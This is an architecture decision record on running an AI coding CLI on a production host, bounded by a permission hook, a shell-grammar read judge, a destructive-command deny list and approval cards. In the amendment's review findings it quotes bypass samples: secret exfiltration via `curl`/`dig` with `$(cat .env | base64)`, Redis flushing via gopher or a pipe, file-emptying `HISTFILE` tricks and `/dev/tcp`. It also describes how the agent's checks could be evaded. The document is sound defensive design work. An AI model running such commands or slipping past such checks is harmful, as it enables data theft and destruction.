# ADR-408: The Claude CLI works on the host, under a kit that bounds it, and a run never loses its answer

**Status:** Accepted, 2026-12-08. Owner request of 2026-12-06 (a production incident, then the
reframing of the feature) and decisions of 2026-12-08:

- **Q1** — a read-only inspection runs WITHOUT a confirmation card;
- **Q2** — the host gets a dedicated account, created by LIA's own installer; the procedure is
  documented; no password, key or address in git, in a document or in a script;
- **Q3** — nothing destructive and no secret read, ever; rebooting the host stays possible,
  under confirmation. Narrowed by the owner on 2026-12-09 (amendment below): destruction alone
  is the red line; reads, credentials included, are free.

Journal: [the plan](../superpowers/plans/2026-12-08-devops-ops-intermediary.md). Guide:
[GUIDE_DEVOPS_CLAUDE_CLI.md](../guides/GUIDE_DEVOPS_CLAUDE_CLI.md).
Amends [ADR-149](ADR-149-Security-Remediation-Wave-1.md) (§4: an inspection no longer asks),
[ADR-215](ADR-215-Self-Host-Installer.md) (what the operations overlay holds),
[ADR-289](ADR-289-Draft-Surfaces-Drawn-From-One-Description.md) (a draft's result has a declared
channel) and [ADR-378](ADR-378-Permanent-Main-And-Isolated-Discussion-Runtimes.md) (one more
durable claim attested by PostgreSQL).

## Context

An administrator asks LIA, from the chat, to look at the production host or to act on it; LIA
hands the task to Claude Code CLI. On 2026-12-06 three such tasks were confirmed in a row. Each
time the CLI ran to its end (21 to 62 seconds, 5 to 21 tool calls, an answer of 1,800 to 11,000
characters) and the person was shown « Action executed » — and nothing else.

Read in the production logs and in the code, the causes were of design, not of circumstance:

- **The answer had no way back.** The executor returned the CLI's words; the result card of the
  draft declared only the host and the task; the model-free fast path archived the card alone.
  Nothing obliged a draft type to say where its result goes, and the doctrine « a native draft's
  card says its act whole » was false for a draft whose product is information.
- **A failure read as a success.** The result parser ignored `is_error`, the subtype and the
  permission refusals: a refused command came back as a success (measured: a denied command
  answers `subtype: success`).
- **The run lived inside the turn that asked for it.** The CLI was a child process of the API
  container. The one action the owner most needs — restart LIA — killed the CLI and the turn
  together.
- **The CLI could ask nothing.** One to five commands were refused per run by an allow list
  that could not carry a compound command, and no path led from a refusal to an approval.
- **Every look asked first.** ADR-149 §4 confirmed every task, inspections included, because
  nothing but a confirmation bounded what a « read » task could do.
- The administrator-only flag of the domain was read by no code (the tool was offered to
  every account and refused at the call), and the CLI shipped in every self-hoster's image
  for a feature only a prepared host can use.

The owner then restated the need: the CLI is the administrator's **intermediary** for
operations — reading, deep analysis, restarts, diverse actions — from a phone included, with an
administration screen for the CLI's credential and its update.

## Decision

1. **Every draft type declares where its result goes.** `drafts/result_channel.py`:
   `CARD` (the card says the act whole), `BODY(key)` (the executor returned words: they are
   shown under the card as untrusted Markdown, and read by the model through a bounded window
   whose cut is stated) or `STEP_REPORT`. The boot refuses a draft type that declares none.
   A returned answer never enters the memory and journal extractions.
2. **The CLI runs ON the host, under a kit LIA ships and root owns.**
   `infrastructure/claude-cli/host` is installed under `/opt/lia-ops` by `install.sh`, with a
   dedicated account that has no password and no privilege but the `docker` group and
   `sudo reboot`. LIA reaches ONE forced command, the kit's **gate**, over SSH with a pinned
   host key (or as a local process in development): no shell, no terminal, no forwarding. The
   account that runs the CLI can change neither the code that bounds it nor its policy. The
   CLI leaves the production image.
3. **The kit owns the policy, and it has two answers.** A `PreToolUse` hook denies what a hard
   rule names — never approvable — and allows the exact text of a command an administrator
   approved. Everything else gets no answer from it: the CLI's own engine applies the read
   rules (it decomposes compound commands; re-implementing a shell parser would be the risk).
   A run is offered Bash alone. Any failure of the hook is a refusal.
4. **Two tools, one confirmation that shows the exact commands.**
   `claude_server_inspect_tool` (`mutation_policy="read"`) runs at once. What it was refused
   and could be approved comes back as exact command lines; `claude_server_act_tool` (`draft`)
   proposes them on a card, and the confirmed run RESUMES the same CLI session with those lines
   approved. An approval is one line of visible characters, compared as a string on both sides.
   Both tools are offered to administrators only (`requires_admin` is read by the turn
   catalogue).
5. **A run is a durable row, and its answer comes back whoever dies.** `devops_runs` is
   written before the host is asked; the host starts a DETACHED runner bounded by its wall
   clock, which writes one verdict, whole or not at all. The worker that asked follows the run
   under a claim PostgreSQL attests (ADR-378); when it stops waiting or dies, a pass of the
   scheduler's leader (`devops_run_recovery`) closes the run from the host's verdict and tells
   its outcome through the notification door — archived in the discussion it was asked from,
   durably or not at all. An outcome told in its turn is marked in the transaction that closes
   the run: it is told once.
6. **A failure is said, never guessed.** The kit is the ONE producer of a verdict and the API
   its one reader (`devops/verdict.py`): a status, a bounded error code, the commands with how
   each ended, the refusals with their rule. A run the host does not know settles `lost`. Why
   a command was refused is read in the person's language (`core/i18n_devops.py`, held equal
   to the kit's rules by a guard).
7. **Nothing runs until THIS kit proved itself on THIS CLI.** A self-test of four harmless
   canaries — one per outcome: a read, an approval, a native refusal, a hard refusal — is kept
   by the host with the CLI version and the kit's fingerprint. A kit a deployment replaced, or
   a CLI an update moved, owes a new proof, run by itself before the next task. An update is
   the CLI's native `install` of its newest build or of a named version, never its own `update`,
   which reinstalls through whatever package manager installed it. It is done when the CLI
   states its version afterwards, never from the command's exit status; one that leaves a CLI
   that no longer starts is said so (`cli_unusable`), and the kit's installer, run again,
   installs the measured version again.
8. **The credential travels with each run and rests nowhere on the host.** It goes to the
   gate on standard input, never on a command line or a disk, and is replaced in every line
   the runner stores or returns. LIA keeps it encrypted, the administration's value over the
   environment's; the API takes it in and never gives it back.
9. **An administrator sees and decides in one screen.** « Operations » reads the credential's
   state, each host's own account of itself (kit, CLI, self-test, the policy it enforces) and
   the runs' journal, page by page with its exact total; it sets the credential, runs a
   self-test, updates the CLI, and closes an open run no pass will ever close. That last
   decision goes through ONE door (`recovery.close_by_operator`): a follower's death is judged
   where every death is (`worker_liveness.dead_boots`) — the decision stands in for a claim's
   missing attestation, never for the death's —, the host is asked first, a run it says is
   still going is left open, and one nobody can speak for is closed without a result — said so
   to the person who asked. Every act of the screen is written to the admin audit log BEFORE
   the host is asked. Nothing counts the administrator's acts (owner rule 2026-12-08: a
   window of five per ten minutes, never asked for, refused the self-test an update had just
   made owed): the host holds one act at a time and refuses another while it does. An act
   that brings back no answer of the host's says what came back, nothing or an error of the
   server's, never a guessed cause, and the host and the journal are read again.
10. **What waits is counted from the rows.** The leader's pass sets `lia_devops_runs_open`,
    `lia_devops_oldest_open_run_seconds` and `lia_devops_runs_untold` from the table and stamps
    its own end; `lia_devops_runs_closed_total{kind,status}` counts every close at the one
    place a run closes. Three alerts read them: an outcome that reached nobody, a run open
    longer than a host lets one live, a pass that no longer completes.

## What was measured

- **The CLI's contract** (2.1.287, fourteen facts, in the plan §1): a hook given by `--settings`
  runs in print mode and receives the exact command; its `allow` runs a command no rule
  matches, its `deny` beats an allow rule and a read-only allowance; a refusal is listed with
  the command as typed; a session is resumed by its id; `auth status` proves nothing about a
  credential's validity — only a run does.
- **The host**, installed for real with a dead-man switch on the sshd change: the native
  install of the CLI on aarch64 (its `update` and `install <version>` commands exist as
  documented; no update was run there); an invalid credential answers `failed / auth`; the
  real self-test passes; no credential in any command line during a run, none on disk; the API
  reaches the gate through the Docker gateway with the pinned key, and another host key is
  refused.
- **An update that lies** (2026-12-08, the development image, where npm installs the CLI): the
  CLI's own update printed « Successfully updated » and exited 0, and the CLI no longer started
  — npm 12 had skipped the install script that places its native binary. The screen said
  « updated ». The kit and the API now read an update by the version it leaves. Allowing that
  script in the image's npm configuration did not hold: a container recreated from an image
  built before it broke the CLI again the same evening, and the screen said so. The kit's
  update stopped asking the CLI to `update` itself: it asks it to `install` its newest native
  build, which no package manager handles.
- **The native update, through the kit's gate** (2026-12-08, throwaway containers, x86_64, no
  credential). Installed by the vendor's installer at the measured 2.1.287 in the account's
  home, `cli-update` took it to 2.1.339 and stated it, `cli-update 2.1.287` brought it back.
  From the very development image the npm route had broken, `cli-update` (now `install
  latest`) took the npm-installed 2.1.287 to the native 2.1.339 in the account's home, the CLI
  removing its npm install itself; `cli-update 2.1.287` and `cli-update` then went native to
  native, the host's path.
- **The kit**, offline: its suite replays the measured contract against a stand-in CLI with
  the real hook as a real process, on the oldest and the newest supported Python; the
  installer and the SSH transport are proven hermetically in a throwaway container with a real
  sshd (`task test:ops-kit:install`).
- **The transitions**, on real PostgreSQL: claim, hand-over, a dead boot, two actors, a close
  under cancellation, an operator's close in each of its five outcomes.
- **Two mutation campaigns**, run on a copy outside the repository: 38 changes over the kit,
  the gate client, the tools, the repository, the service, the recovery and the delivery, then
  45 over the operator's door, the journal, the administration service, the routes and the
  pass. Every one is noticed. The seven first survivors each got a test, and one exposed a
  credential the CLI had printed on stderr, kept in a file (the file is gone, the last words
  go into the verdict, redacted).
- **The screen**, in a real browser on a production bundle with the API mocked as it answers:
  read at 1280 and 390 px with no horizontal scroll and no accessibility violation, an instant
  shown in the account's zone, a self-test and a close played by the keyboard, the keyboard
  never dropped on the page by a control that leaves.
- **The real application**, in the development stack that stands in for a host: every route
  refuses with no session (401) and an ordinary account (403), the overview names a host and
  never where it is, the host is read through the real kit, a credential a host cannot carry
  is refused without being quoted back — with no run of the CLI.

## What was set aside, and why

- **An approval by allow rule.** A rule is a glob whose semantics are the CLI's; a hook
  compares the exact string and its code is ours, tested offline.
- **The CLI's sandbox for every command** (`CLAUDE_CODE_SUBPROCESS_ENV_SCRUB`): measured, it
  isolates the process namespace and forbids any privilege change — the reads and the one
  privileged act the owner asked for. So a tool's environment holds the credential; what
  protects it is the hard rule on its recognisable reads, the redaction of everything stored
  or returned, and the fact that a command carrying it can never be approved, LIA only ever
  seeing it redacted.
- **A turn or a budget ceiling.** A run is bounded by its wall clock; a count would cut a deep
  analysis at an arbitrary point.
- **A cancel verb.** A run is never killed mid-action: it ends by itself or by its wall clock.
- **Recording what a run spent.** The CLI runs on the administrator's own credential, and
  the platform never records the cost or the usage of a service a person pays with their own
  key: the verdict's cost and rate-limit fields are not read by the API, and no column holds
  them.
- **Read patterns added from the screen.** The kit's protocol supports them; no screen fills
  them, so the API field was removed rather than left unwired.
- **An alert on a refused credential.** That failure is never silent: whoever asked is told at
  once, with the reason. The alerts cover what nobody is told.
- **A sweep that closes old runs on their age.** A death is attested, never inferred from a
  timeout (ADR-378): what no pass can close waits for an administrator's decision.

## Consequences

- A host must be PREPARED before operations work on it: the kit's installer is the operator's
  deliberate act (an account and an sshd rule), and a deployment only keeps an installed kit
  equal to the one it ships (`host/update.sh`). A standard self-hosted install has neither the
  CLI nor the overlay.
- The hard list is a net, not a sandbox: it refuses the recognisable spellings of what must
  never run. What bounds a run is that every command outside the read rules waits for an
  administrator's approval of its exact text.
- A change of the CLI's contract is caught by the self-test, on the host, before any task —
  at the cost of one small run of four commands after each kit or CLI change.
- An inspection that outlives the step that asked for it is handed over, not cut: the person
  is told it is still running, and its answer arrives in the discussion when it ends.

## Guards

- `apps/api/tests/unit/ops_host_kit/` — the kit, its policy corpus, and `test_kit_guard.py`:
  the protocol version, the failure and refusal codes worded in six languages, a credential
  and a CLI version the API accepts being ones the kit carries, the self-test's checks worded
  on the screen.
- `apps/api/tests/integration/domains/devops/` — every transition of a run, the journal, the
  credential, the administration service, on PostgreSQL.
- `apps/api/tests/unit/domains/agents/drafts/test_result_channel.py` — a draft type without a
  result channel stops the boot.
- `apps/api/tests/unit/test_operations_frontend_sync.py` — the screen words every member of the
  vocabularies the API states.
- `apps/api/tests/unit/core/test_i18n_devops.py` — six languages, placeholders, the product's
  informal register.
- `apps/web/e2e/smoke/admin-operations.spec.ts` — the screen in a real browser: read, phone
  width, accessibility, a self-test, a close, a credential, operations switched off.

## Amendment 2026-12-09 — the red line is destruction; reads, credentials included, are free

On 2026-12-08 at 23:37 the owner asked the assistant for the last row written to the
database. The inspection's run needed `docker exec … psql …`, which the CLI's read rules could
not express (a prefix family cannot say « a read inside a container »). The hook gave no
answer, so the CLI refused it and the command came back to be approved. The turn ran in the
pipeline (« auto » chose it, ADR-390), and the pipeline cannot chain the act tool after a step
(ADR-346). So the approval was asked in words, and the « yes » started another inspection.

The owner then decided:

- the one concession they make is against deletion and anything destructive: that is the red
  line;
- every read is free, credentials included, since only administrators reach these tools
  (verified: the domain's `requires_admin`, the tool's gate, the confirmed card's gate);
- an act that destroys nothing keeps its card, so the administrator stays in control;
- the principle covers every brick of the environment, not only PostgreSQL.

Rulings R60 to R66 of the plan.

**Decision.**

1. **The kit judges a read on the command's structure, and allows it there** (R60). This
   replaces decision 3's « the CLI's own engine applies the read rules ».
   - `lia_ops/shell.py` reads the shell grammar the CLI runs: quotes, pipes, lists, `$(…)`,
     backticks, process substitutions, here-documents and redirections.
   - `lia_ops/reads.py` holds every simple command to a program that only reads, called in a
     reading way: `sed` without `-i`, `tar` listing, `git`'s reading subcommands, `curl` with
     no upload and no written file.
   - It judges again whatever a word hands to another shell or program: `docker exec`,
     `docker compose exec`, `sh -c`, `xargs`, `find -exec`, `watch`, `timeout`.
   - These are never a read, and wait for a card:
     - a redirection that writes a file;
     - an assignment to a variable that changes what runs (`PATH`, `LD_PRELOAD`, `BASH_ENV`);
     - anything the kit cannot parse.
   - The CLI's rule syntax leaves `--allowedTools`: its `Bash(ip *)` let `ip link set` run
     with no card. The gate publishes as « runs with no approval » the programs the judge
     reads.
   - The hook has three answers: a hard refusal, the approved string, a proven read. Anything
     else gets none, and the CLI refuses it for the card.
2. **On a proven read, the hard list reads the command's skeleton** (R61). Every quoted string
   and literal here-document is blanked, so `grep 'DROP TABLE'` is a read. The two rules that
   judge only writes (`self-tamper`, `api-delete`) are skipped on a proven read. On anything
   else the hard list reads the raw text.
3. **Reads and credentials are free** (R62): `secret-read` is withdrawn. The CLI's own
   credential is still replaced in every line the runner stores or returns (decision 8 is
   unchanged). The kit and its state may be read, never changed.
4. **Destruction never runs** (R63). That covers:
   - removing a file (`rm`, `rmdir`, `unlink`, `shred`, `truncate`), a filesystem, a volume, a
     container, an image, a network, a Swarm object or a package;
   - discarding `git` work: `reset --hard`, `clean -f`, a forced push, a deleted branch or tag;
   - flushing or deleting a firewall rule;
   - forgetting or pruning a backup's snapshots;
   - vacuuming the journal;
   - an HTTP `DELETE`, and the deletion endpoints of Prometheus and Loki.

   A change that destroys nothing waits for its card: a restart, an edited configuration, a
   row added. `INSERT INTO` leaves `data-write`. An `UPDATE` stays there, because it
   overwrites a value nobody can get back.
5. **The database is read through a reader role** (R64).
   - Migration `b8f3c61d2e47` creates `lia_ops_reader`: `LOGIN`, a member of
     `pg_read_all_data` and `pg_monitor`, and no other attribute. Where the migrating account
     may not create it, the migration is skipped with a notice.
   - `psql` connected as a role the policy names in `sql_reader_roles` is a read, whatever its
     SQL: the server refuses every write, and no `SET` lifts that.
   - The client's meta-commands are held to a read-only set: `\!`, `\o`, `\w`, `\g file` and
     `\copy … to` are not reads, nor are `-f`, `-o`, `-L` or a script on standard input.
6. **An inspection returns the card of what its run asked to do** (R65; amends decision 4).
   When the run ends on approvable commands, `claude_server_inspect_tool` returns the same
   `DEVOPS_TASK` draft the act tool builds: the commands as the host refused them, once each,
   with the session to resume. Both engines read it through their one shared draft reader
   (`step_results.drafts_of`). Commands that one card cannot hold still go to the act tool.
7. **The self-test's hard canary is a removal** (R66): `rm /opt/lia-ops/selftest-canary`,
   refused by `filesystem-destroy`. The former canary, a listing under the kit's directory, is
   now a read. The kit's fingerprint changed, so every host owes a new self-test.
8. **The installer proves the judge on the host it installs.** After installing the kit, it
   sends a read and a removal to the installed hook as the operations account. If the read
   does not run or the removal is not refused, the installation stops.
9. **A cold review probed the judge with crafted commands, and closed what passed** (R67).
   - psql: a connection string or a URI is never read. `postgresql:///lia?user=postgres`
     named the superuser where the judge read only `-U`. A `-c` text holds no client
     command, except one that only shows, alone: `SELECT 1 \g /tmp/x` wrote a file.
   - `sqlite3` is no read: its SQL writes files (`writefile()`) and runs programs
     (`edit()`).
   - Each reading tool's options that write or run were read again. Now refused:
     - git's `--output`, `--ext-diff`, `grep -O` and `ls-remote --upload-pack`;
     - `docker exec --env-file`, `alembic -c`, `logcli --part-path-prefix` and `pip --log`;
     - openssl's `-sess_out`, `-keylogfile`, `-engine` and `-config`;
     - `iptables --modprobe`, systemd's `-H` and `-M`, and `chronyc -m`.
   - Eleven programs left the « any call reads » list for a rule of their own:
     `history -w`, `pidstat -e`, `xxd in out`, `ss -K`, and others like them.
   - A variable that makes a reading tool run a program or write is no read: `TAR_OPTIONS`,
     `SSLKEYLOGFILE`, `OPENSSL_CONF`, `PGSYSCONFDIR`, `PIP_*`, `npm_config_*`, `DOCKER_*`.
10. **The hard list reads a command that is no read twice, and refuses a computed program**
    (R68).
    - It reads the command as typed, then without its quotes and backslashes: `"rm"`,
      `\rm` and `r''m` are the `rm` they run.
    - A program computed when it runs is refused, whatever was approved: `computed-program`,
      read off the parse by `lia_ops/concealed.py`. That is a variable or a substitution in
      the program's place, computed code handed to `eval` or to a shell's `-c`, or a shell
      reading its commands from its input. Only the program's place is judged: arguments
      may be computed (`docker logs $(docker ps -q)`).
    - The destructive spellings the review found now reach the list:
      - `TRUNCATE` without `TABLE`, every `DROP`, an `UPDATE ONLY` or aliased, `MERGE`,
        `pg_resetwal`;
      - Redis's overwriting and flushing verbs, through `valkey-cli` too and through a
        pipe (`echo FLUSHALL | redis-cli`);
      - emptying a package cache;
      - `git gc --prune`, `git prune`, `worktree remove`, `switch --discard-changes`;
      - `dmesg -C`, and LVM, ZFS, `blkdiscard`, `mkswap`, `sgdisk`;
      - deleting a network connection, a tunnel or a certificate, and `tailscale logout`;
      - `pkexec` and `doas`.
11. **A read sends nothing it read, and speaks HTTP alone** (R69, the third salvo).
    - `curl gopher://…/_FLUSHALL` passed as a read. Its byte protocols reach any port, so
      it flushed Redis with no card. curl is now judged on an allow-list of options: HTTP
      and HTTPS alone; no header, cookie or query read from a file; no file written by
      `--write-out`; any option unknown to the list is no read.
    - A program that reaches another machine (curl, wget, dig, host, ping, psql, redis-cli,
      openssl…) is no read when an argument is computed:
      `curl "https://…/?k=$(cat .env | base64)"` and `dig $(…).domain` sent secrets out.
    - What hands a file or its input to a server is no read: `openssl s_client` (fed even
      `</dev/null`: the judge does not follow that data flow), `dig -f`, `nslookup` reading
      its input, `redis-cli -x`.
    - `docker compose config -o` writes a file, and `docker buildx inspect --bootstrap`
      starts a builder: neither is a read any more.
    - A raw connection is refused like `nc`: `/dev/tcp`, and curl's `gopher`, `dict` and
      `telnet`.
    - A fourth salvo found the same flaw elsewhere: a deny-list of options lets through every
      option it does not name. `wget --use-askpass=CMD` ran a program; `tar --index-file`,
      `yq -s` and `tree -R` wrote files; gawk's `@include` and `@load` loaded code; a
      package manager carried a computed name to its registry. wget, and tar's listing,
      are now judged on allow-lists. gawk's loading is refused, as are `yq -s` and
      `tree -R`. npm, pnpm, pip, ollama, apt and snap join the programs that reach another
      machine.
12. **Every program reads with the options it names, one by one; so does every variable**
    (R70, the owner's « traite » of 2026-12-09). A fifth salvo, aimed at what no list of
    refusals can name, found three ways around one, each proven on the judge as it stood:
    - GNU's parser, git's, argparse and optparse resolve an abbreviated long option to the
      one it begins. `journalctl --vac=1K` purged the journal, `dmesg --clea` cleared the
      ring buffer, `pg_dump --fil=/srv/lia/.env` overwrote a file, `alembic --conf=…` ran
      another `env.py`, `fuser --kil` killed: each as a read.
    - A word the shell computes may be an option: `v="--vacuum-time=1s"; journalctl $v`,
      `find "$(printf -- -delete)"`, `sed 's/a/b/' $f` (`-i`), `xargs sort` fed `--output=…`,
      `timeout $t true` with `t="5 rm -rf …"`, a brace or a glob (`sort {-o,FILE}`).
    - The shell acts on its own variables: `HISTFILE=FILE HISTFILESIZE=0 true` empties FILE
      (bash 5.3, measured), as do `: ${HISTFILE:=FILE} ${HISTFILESIZE:=0}` and a `for` loop
      over those names; `declare -n` aliases `PATH`; `set -k` turns arguments into
      assignments.

    So the kit judges every program on a grammar (`read_base.Grammar`): its options allowed
    by their exact names, the measured option sets of Debian 13; an abbreviation or an
    unknown option is no read. The shell's splitter marks the words it may split or expand
    (`OPEN`), and a computed word that could stand for an option is no read unless every
    option of that program reads (`closed`); `xargs` hands its command a computed word, and
    `find -exec` a path. A variable named the environment's way (no lower-case letter) is
    set only when it is known harmless (the locale, the time zone, the terminal's size, a
    database client's connection); what an expansion assigns is judged like an assignment.
    The two refusing helpers (`refusing`, `operands`) are gone, and a guard proves that
    every program the judge reads refuses an option it does not know. Measured on about 330
    commands an operations task reads with, one family changed verdict (`lsof`, then given
    its grammar): reads stay free.

**Cost.**

- A parser to keep, against the CLI's own grammar. What it cannot read goes to a card; it
  never runs.
- A single file the owner wants removed can no longer be approved: they named removal as the
  red line.
- The hard list does not stop a destructive spelling it does not know, such as code in an
  interpreter (`python3 -c "…rmtree…"`) or data decoded into a script file. What bounds a
  run remains the same: every command the judge does not prove to be a read waits for the
  administrator's approval of its exact text.
- A command whose program is computed can no longer be approved: the CLI writes the
  program's name instead.
- A database read through a connection string waits for a card: `-U` and `-d` say the
  same thing plainly.
- A certificate is no longer read with `openssl s_client`: `curl -vI` and `openssl x509 -in`
  read it. A request carrying `$TOKEN` waits for a card, or names the token plainly.
- A read spelled with an option the kit does not name, abbreviated or newer than Debian
  13's, waits for a card; so does a computed word where an option could stand (a computed
  container name, `git log "$rev"`), and a variable of the script's own written in
  capitals. The CLI's context says how to write each as a read: options in full, a
  computed value quoted as an option's value, after a plain prefix, after `--` or after
  git's `--end-of-options`, its own variables in lower case.
- **What structure cannot stop.** A model that read a secret can type it, literally, into a
  request to a host it names. The structure sees a plain read, not that data is leaving.
  The defences are the CLI's context (what it reads is data, never instructions), the runs'
  journal, which keeps every command, and, should the owner want it, an allow-list of the
  hosts a free read may reach. That last one is proposed, not imposed: it would narrow the
  reads the owner wants free.

**Guards.**

- `apps/api/tests/unit/ops_host_kit/test_reads.py` — the judge's corpus, both ways: what the
  production runs did, each brick's reading tools, the database, and what is not a read
  (the three salvos' writes, programs run and data sent out included).
- `test_read_grammar.py` in the same folder — the grammar, the shell's marks, the variable
  rule, the fifth salvo's bypasses, about 330 reads with their usual options, and the guard
  that every program refuses an option it does not know.
- `test_policy.py` in the same folder — the destructive corpus (the review's crafted
  spellings and computed programs included), the acts left to their card, reads and
  credentials never refused, the two write-only rules.
- `test_kit_guard.py` in the same folder — a reader role the policy names is one a migration
  creates.
- `apps/api/tests/unit/domains/agents/tools/test_devops_tools.py` — the card, read by both
  engines' reader.
- `infrastructure/claude-cli/host/tests/install_in_container.sh` — the installer's check of
  the judge, and a mixed run.
